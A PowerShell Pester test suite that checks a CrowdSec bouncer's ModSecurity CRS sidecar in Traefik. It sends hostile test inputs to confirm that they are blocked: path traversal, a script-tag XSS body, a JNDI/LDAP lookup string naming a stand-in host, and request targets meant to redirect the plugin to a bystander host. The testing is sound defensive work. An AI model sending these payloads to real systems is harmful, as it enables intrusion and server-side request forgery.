#!/usr/bin/env pwsh

# ModSec leg alone (dynamic/modsec.yml): inspect-only Apache CRS sidecar waf-modsec-test.
# A CRS block is proven twice: the client sees a=ban,r=modsec, and the sidecar error log names the
# rule for a URI only this test sent. Client identity is X-Forwarded-For only.

BeforeAll {
    . "$PSScriptRoot/TestUtils.ps1"

    $script:TraefikUrl = "http://localhost:8000"
    $script:ClientIP = "172.19.0.50"
    $script:Sidecar = "waf-modsec-test"
    $script:Bystander = "bystander-test"
    $script:Header = "X-Crowdsec-Remediation"

    $result = Wait-ForCondition -Description "ModSec allow route" -TimeoutSeconds 90 -RetryIntervalSeconds 3 -Condition {
        $response = Test-HttpRequest -Endpoint "/modsec-allow" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
        return ($response.StatusCode -eq 200)
    }
    if (-not $result.Success) {
        throw "ModSec allow route failed to become ready"
    }

    # CRS rule ids the sidecar logged for one URI.
    function script:Get-CrsRuleIds {
        param([string]$Since, [string]$Uri)
        $lines = Get-ContainerLogLines -Container $script:Sidecar -Since $Since -Contains @("[uri `"$Uri`"]")
        return @($lines | ForEach-Object { [regex]::Matches($_, '\[id "(\d+)"\]') | ForEach-Object { $_.Groups[1].Value } } | Sort-Object -Unique)
    }
}

Describe "CrowdSec Bouncer ModSec CRS sidecar" {
    Context "Inspect-only Apache CRS" -Tag "modsec" {
        It "Should allow a benign request and report ms=ok" {
            $response = Test-HttpRequest -Endpoint "/modsec-allow" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $response.StatusCode | Should -Be 200
            $response.Content | Should -Match "Hostname:"
            Get-ResponseHeader $response $script:Header | Should -Match "^a=pass,.*ms=ok$"
        }

        It "Should relay the CRS 403 for a path traversal and log the rule on the sidecar" {
            $since = Get-LogSince
            $uri = "/modsec-crs/lfi-$(Get-Random)"
            $response = Test-HttpRequest -Endpoint "$($uri)?test=../etc" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $response.StatusCode | Should -Be 403
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec"
            $response.Content | Should -Match "Forbidden" -Because "the visitor gets the page ModSecurity produced"
            $response.Content | Should -Not -Match "Hostname:" -Because "the origin must not be called"
            # .NET reorders Cache-Control directives when it parses the response, so compare them sorted.
            $cacheControl = (@($response.Headers["Cache-Control"]) -join "," -split "," | ForEach-Object { $_.Trim() } | Sort-Object) -join ", "
            $cacheControl | Should -Be "no-cache, no-store" -Because "the CRS block page has no Cache-Control of its own, so it gets the no-store default"

            $wait = Wait-ForCondition -Description "CRS rule 930110 in the sidecar log" -TimeoutSeconds 10 -Silent -Condition {
                $script:Rules = Get-CrsRuleIds -Since $since -Uri $uri
                return ($script:Rules -contains "930110")
            }
            $wait.Success | Should -Be $true -Because "rule ids logged: $($script:Rules -join ',')"
        }

        It "Should send a GET body to CRS, which blocks it with rule 920170" {
            # The plugin has no method list of its own: CRS decides what a GET with a body means.
            $since = Get-LogSince
            $uri = "/modsec-allow/get-body-$(Get-Random)"
            $response = Test-HttpRequest -Endpoint $uri -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -Method GET -Body "x" -ExtraHeaders @{ "Content-Type" = "text/plain" }
            $response.StatusCode | Should -Be 403
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec"
            $wait = Wait-ForCondition -Description "CRS rule 920170 in the sidecar log" -TimeoutSeconds 10 -Silent -Condition {
                $script:Rules = Get-CrsRuleIds -Since $since -Uri $uri
                return ($script:Rules -contains "920170")
            }
            $wait.Success | Should -Be $true -Because "rule ids logged: $($script:Rules -join ',')"
        }

        It "Should let an OPTIONS request with a clean body through" {
            $response = Test-HttpRequest -Endpoint "/modsec-allow/options-body" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -Method OPTIONS -Body '{"probe":1}' -ExtraHeaders @{ "Content-Type" = "application/json" }
            $response.StatusCode | Should -Be 200 -Because "only CRS judges a body; the plugin does not reject by method"
        }

        It "Should block an XSS payload in a POST body" {
            $since = Get-LogSince
            $uri = "/modsec-allow/xss-body-$(Get-Random)"
            $response = Test-HttpRequest -Endpoint $uri -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -Method POST -Body "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E" `
                -ExtraHeaders @{ "Content-Type" = "application/x-www-form-urlencoded" }
            $response.StatusCode | Should -Be 403
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec"
            $wait = Wait-ForCondition -Description "CRS XSS rule in the sidecar log" -TimeoutSeconds 10 -Silent -Condition {
                $script:Rules = Get-CrsRuleIds -Since $since -Uri $uri
                return (@($script:Rules | Where-Object { $_ -like "941*" }).Count -gt 0)
            }
            $wait.Success | Should -Be $true -Because "the body must reach CRS; rule ids logged: $($script:Rules -join ',')"
        }

        It "Should leave the decision on Expect: 100-continue to CRS" {
            $response = Test-HttpRequest -Endpoint "/modsec-allow/expect" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -Method POST -Body "a=1" `
                -ExtraHeaders @{ "Content-Type" = "application/x-www-form-urlencoded"; "Expect" = "100-continue" }
            $response.StatusCode | Should -Be 403 -Because "the origin receives Expect, so CRS must see it and apply rule 920450"
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec"
        }

        It "Should block a CRS payload in the <Name> header" -ForEach @(
            @{ Name = "X-Probe" }
            @{ Name = "Trailers" }
        ) {
            $response = Test-HttpRequest -Endpoint "/modsec-allow/header" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -ExtraHeaders @{ $Name = '${jndi:ldap://probe.invalid/a}' }
            $response.StatusCode | Should -Be 403 -Because "the origin receives this header, so CRS must see it"
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec"
        }

        It "Should inspect a request that asks for a WebSocket upgrade" {
            $response = Test-HttpRequest -Endpoint "/modsec-allow/?test=../etc" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -ExtraHeaders @{ "Connection" = "Upgrade"; "Upgrade" = "websocket" }
            $response.StatusCode | Should -Be 403
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec"
        }

        It "Should hand the origin the same body the sidecar inspected" {
            $marker = "body-marker-$(Get-Random)"
            $response = Test-HttpRequest -Endpoint "/modsec-ws/echo" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -Method POST -Body "payload=$marker" -ExtraHeaders @{ "Content-Type" = "application/x-www-form-urlencoded" }
            $response.StatusCode | Should -Be 200
            $response.Content | Should -Match $marker -Because "the buffered body must be replayed to the origin"
        }

        It "Should return 413 without calling the sidecar when the body exceeds modsecBodyLimit" {
            $since = Get-LogSince
            $uri = "/modsec-body/too-large-$(Get-Random)"
            # The body carries a CRS payload: if it reached the sidecar, the sidecar would log a rule.
            $body = "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E&pad=" + ("a" * 2048)
            $response = Test-HttpRequest -Endpoint $uri -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -Method POST -Body $body -ExtraHeaders @{ "Content-Type" = "application/x-www-form-urlencoded" }
            $response.StatusCode | Should -Be 413
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=error,r=body-too-large"
            Start-Sleep -Seconds 1
            Get-CrsRuleIds -Since $since -Uri $uri | Should -BeNullOrEmpty -Because "an oversize body is rejected before the sidecar"
        }
    }

    Context "bouncerModsecFailureAction when the sidecar is unreachable" -Tag "modsec" {
        It "Should continue to the origin with passthrough (the default)" {
            $response = Test-HttpRequest -Endpoint "/modsec-fail-pass" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $response.StatusCode | Should -Be 200
            $response.Content | Should -Match "Hostname:"
            Get-ResponseHeader $response $script:Header | Should -Match "^a=pass,.*ms=fail,ms-r=down$"
        }

        It "Should serve the ban page with ban" {
            $response = Test-HttpRequest -Endpoint "/modsec-fail-ban" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $response.StatusCode | Should -Be 403
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec-failure"
            $response.Content | Should -Match "E2E_CUSTOM_BAN_PAGE_MARKER"
            $response.Content | Should -Match "reason: MODSEC"
        }

        It "Should serve the captcha page with captcha" {
            $response = Test-HttpRequest -Endpoint "/modsec-fail-captcha" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $response.StatusCode | Should -Be 200
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=captcha,r=modsec-failure"
            $response.Content | Should -Match "E2E captcha challenge"
        }
    }

    Context "WebSocket through the ModSec leg" -Tag "modsec" {
        It "Should echo two WebSocket frames after the handshake is inspected" {
            $first = "ws-echo-a-$(Get-Random)"
            $second = "ws-echo-b-$(Get-Random)"
            $echoed = Invoke-WebSocketEcho -Uri "ws://localhost:8000/modsec-ws" -Message @($first, $second)
            $echoed | Should -Be @($first, $second) -Because "inspecting the handshake GET must leave a working tunnel, not a 101-only upgrade"
        }

        It "Should block a WebSocket handshake that carries a CRS payload" {
            $response = Test-HttpRequest -Endpoint "/modsec-ws?test=../etc" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -MaximumRedirection 0 -ExtraHeaders @{
                    "Upgrade"               = "websocket"
                    "Connection"            = "Upgrade"
                    "Sec-WebSocket-Key"     = "dGhlIHNhbXBsZSBub25jZQ=="
                    "Sec-WebSocket-Version" = "13"
                }
            $response.StatusCode | Should -Be 403 -Because "Upgrade headers must not skip CRS"
        }

        It "Should inspect a forged Upgrade header without a Connection upgrade token" {
            $response = Test-HttpRequest -Endpoint "/modsec-crs/?test=../etc" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -MaximumRedirection 0 -ExtraHeaders @{ "Upgrade" = "websocket" }
            $response.StatusCode | Should -Be 403 -Because "a lone Upgrade header must still be CRS-inspected"
        }
    }

    # The sidecar URL is modsecUrl followed by the request URI. A URI that does not start with a slash can
    # turn modsecUrl into credentials and name another host: http://waf:8080@bystander/x. No route names the
    # bystander service, so one line in its access log means the plugin called a host the client chose.
    Context "Only modsecUrl is called" -Tag "modsec" {
        It "Should see a request to the bystander in its log" {
            # Without this, the checks below would also pass with a bystander that is down or does not log.
            $since = Get-LogSince
            $marker = "control-$(Get-Random)"
            docker exec traefik-test wget -q -O /dev/null "http://bystander/$marker" 2>&1 | Out-Null
            $wait = Wait-ForCondition -Description "control request in the bystander log" -TimeoutSeconds 10 -Silent -Condition {
                return (@(Get-ContainerLogLines -Container $script:Bystander -Since $since -Contains @($marker)).Count -gt 0)
            }
            $wait.Success | Should -Be $true -Because "Traefik reaches the bystander by name, and nginx logs every request"
        }

        It "Should inspect a path that a rewrite left without a leading slash, on its own sidecar" {
            $ordinary = Test-HttpRequest -Endpoint "/modsec-rewrite/ok" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $ordinary.StatusCode | Should -Be 200 -Because "the rewrite serves ordinary paths"

            $since = Get-LogSince
            $marker = "rewritten-$(Get-Random)"
            $response = Invoke-RawHttpGet -RequestTarget "/modsec-rewrite@bystander/$($marker)?test=../etc" -IP $script:ClientIP
            Start-Sleep -Seconds 1
            @(Get-ContainerLogLines -Container $script:Bystander -Since $since -Contains @($marker)) | Should -BeNullOrEmpty -Because "the client must not choose the host the plugin calls"
            $response.StatusCode | Should -Be 403
            Get-Verdict ($response.Headers[$script:Header]) | Should -Be "a=ban,r=modsec"
            $wait = Wait-ForCondition -Description "CRS rule 930110 in the sidecar log" -TimeoutSeconds 10 -Silent -Condition {
                $script:Rules = Get-CrsRuleIds -Since $since -Uri "/@bystander/$marker"
                return ($script:Rules -contains "930110")
            }
            $wait.Success | Should -Be $true -Because "the configured sidecar inspects the request; rule ids logged: $($script:Rules -join ',')"
        }

        It "Should not call the bystander for an opaque request target" {
            # Traefik answers these 400 at the entry point. The plugin relies on that check and has none of its own.
            $since = Get-LogSince
            $marker = "opaque-$(Get-Random)"
            foreach ($target in @("x:@bystander/$marker", "http:@bystander/$marker", "x:@bystander:80/$marker")) {
                $response = Invoke-RawHttpGet -RequestTarget $target -IP $script:ClientIP
                $response.StatusCode | Should -Be 400 -Because "target $target is not a valid request target"
            }
            Start-Sleep -Seconds 1
            @(Get-ContainerLogLines -Container $script:Bystander -Since $since -Contains @($marker)) | Should -BeNullOrEmpty
        }
    }

    Context "bypassModsec action rule" -Tag "modsec" {
        It "Should skip the sidecar only on the matching path" {
            $skipped = Test-HttpRequest -Endpoint "/modsec-skip/ok?test=../etc" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $skipped.StatusCode | Should -Be 200
            $blocked = Test-HttpRequest -Endpoint "/modsec-skip/hit?test=../etc" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $blocked.StatusCode | Should -Be 403
            Get-Verdict (Get-ResponseHeader $blocked $script:Header) | Should -Be "a=ban,r=modsec"
        }
    }

    # HTTP/2 (h2c) bodies without Content-Length: read and inspected like any other, under
    # modsecBodyReadTimeout (upstream issue maxlerebourg/crowdsec-bouncer-traefik-plugin#405).
    Context "Bodies without Content-Length over HTTP/2" -Tag "modsec" {
        It "Should let the restic init shape through: an empty POST without Content-Length" {
            $response = Invoke-H2cUnknownLengthRequest -Endpoint "/modsec-allow/restic-repo/?create=true" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl
            $response.StatusCode | Should -Be 200 -Because "an empty body of unknown length is inspected and allowed, not dropped"
            $response.Content | Should -Match "Hostname:"
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=pass"
        }

        It "Should send a body without Content-Length to CRS, which blocks the XSS payload" {
            $since = Get-LogSince
            $uri = "/modsec-allow/xss-no-length-$(Get-Random)"
            $response = Invoke-H2cUnknownLengthRequest -Endpoint $uri -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -BodyText "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E" -ContentType "application/x-www-form-urlencoded"
            $response.StatusCode | Should -Be 403 -Because "leaving out Content-Length must not skip CRS"
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=ban,r=modsec"
            $wait = Wait-ForCondition -Description "CRS XSS rule in the sidecar log" -TimeoutSeconds 10 -Silent -Condition {
                $script:Rules = Get-CrsRuleIds -Since $since -Uri $uri
                return (@($script:Rules | Where-Object { $_ -like "941*" }).Count -gt 0)
            }
            $wait.Success | Should -Be $true -Because "the body must reach CRS; rule ids logged: $($script:Rules -join ',')"
        }

        It "Should answer 400 a=error,r=body-read-timeout at the deadline for a body that stalls" {
            $response = Invoke-H2cUnknownLengthRequest -Endpoint "/modsec-stall/upload" -IP $script:ClientIP -TraefikUrl $script:TraefikUrl `
                -BodyText "x" -ContentType "application/octet-stream" -StallSeconds 8
            $response.StatusCode | Should -Be 400 -Because "modsecBodyReadTimeout blocks whatever bouncerModsecFailureAction says"
            Get-Verdict (Get-ResponseHeader $response $script:Header) | Should -Be "a=error,r=body-read-timeout"
            $response.Content | Should -Not -Match "Hostname:" -Because "the origin must not be called"
            $response.ElapsedMs | Should -BeLessThan 6000 -Because "the plugin cuts the read at the 2 s deadline, before the body ends at 8 s"
        }
    }
}
